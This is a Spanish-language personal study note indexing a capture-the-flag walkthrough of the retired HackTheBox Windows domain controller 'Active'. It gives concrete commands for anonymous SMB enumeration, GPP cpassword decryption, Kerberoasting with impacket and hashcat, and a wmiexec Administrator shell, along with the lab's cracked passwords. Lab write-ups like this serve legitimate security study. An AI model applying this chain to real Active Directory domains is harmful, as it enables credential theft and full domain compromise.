---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Active"
formato: máquina
leido: 
aliases:
  - HTB Active
  - Active
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-active

## De qué va

Máquina **Active** de HackTheBox (Windows, Controlador de Dominio, dificultad Fácil, retirada). AD de manual en dos golpes: una **contraseña GPP** (`cpassword`) leída de un share SMB anónimo da el primer usuario, y un **Kerberoasting** contra una cuenta con SPN da el Administrator del dominio.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Dominio = `active.htb` (`10.10.10.X`); atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` (DC `active.htb`) → **SMB anónimo**, share `Replication` legible → `Groups.xml` con **GPP `cpassword`** → `gpp-decrypt` → `SVC_TGS` → enum autenticada: `Administrator` tiene SPN → **Kerberoasting** (`GetUserSPNs -request`) → `hashcat -m 13100` → `Ticketmaster1968` → `wmiexec` como Administrator.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Active Directory]]
>
> 1. `nmap -p- -sS --min-rate 3000` + `-sCV` → 53/88/135/139/389/445/636/3268… → **Controlador de Dominio**, dominio `active.htb` → `/etc/hosts`.

^recon

## SMB anónimo → GPP cpassword

> **Técnica:** [[SMB - sesión nula e IPC$]] · [[SMB - matriz de referencia]] · GPP `cpassword` (candidato a zettel)
>
> 1. `smbclient -L //10.10.10.X` (login anónimo OK) + `smbmap -H 10.10.10.X` → el share **`Replication`** es **READ ONLY** anónimo (réplica de SYSVOL con GPOs).
> 2. Descarga recursiva (`smbclient //10.10.10.X/Replication`, `RECURSE ON`, `mget *`) → aparece `Groups.xml`, un **Group Policy Preference** con atributo `cpassword`.
> 3. El `cpassword` está cifrado AES-256 **con una clave que Microsoft publicó** → `gpp-decrypt <cpassword>` → `SVC_TGS:GPPstillStandingStrong2k18`.
> 4. **Confirma:** `smbmap -u SVC_TGS -p ... ` ahora autentica; leo `user.txt` del share `Users`.

^gpp

## Kerberoasting → Administrator

> **Técnica:** [[Kerberoasting]] · [[AD roasting - matriz de referencia]] · [[Cracking offline - matriz de referencia]] · [[Hashcat rules - matriz de referencia]]
>
> 1. Enum autenticada (`ldapsearch` con filtro `serviceprincipalname=*/*`, o `rpcclient enumdomusers`) → la cuenta **`Administrator` tiene un SPN** (`active/CIFS`), rarísimo y kerberoasteable.
> 2. `impacket-GetUserSPNs active.htb/svc_tgs -dc-ip 10.10.10.X -request` → hash `$krb5tgs$23$*Administrator$...`.
> 3. Crack: `hashcat -m 13100 hash rockyou.txt` → `Ticketmaster1968`.
> 4. **Confirma:** `impacket-wmiexec active.htb/administrator:Ticketmaster1968@10.10.10.X` → shell como `active\administrator`; `root.txt`.

^kerberoast

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[SMB - sesión nula e IPC$]] · [[Kerberoasting]] · [[AD roasting - matriz de referencia]] · [[Cracking offline - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-active`)
- [ ] Candidato a zettel: **GPP `cpassword`** — credenciales en `Groups.xml` dentro de SYSVOL/Replication, descifrables con la clave pública de Microsoft (`gpp-decrypt`). Patrón AD clásico, sin nota propia.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Active es el par mínimo del AD roto: **secreto legible por anónimo** (GPP) + **cuenta de servicio kerberoasteable**. Datos del box son de un retirado público: no es dato de cliente.
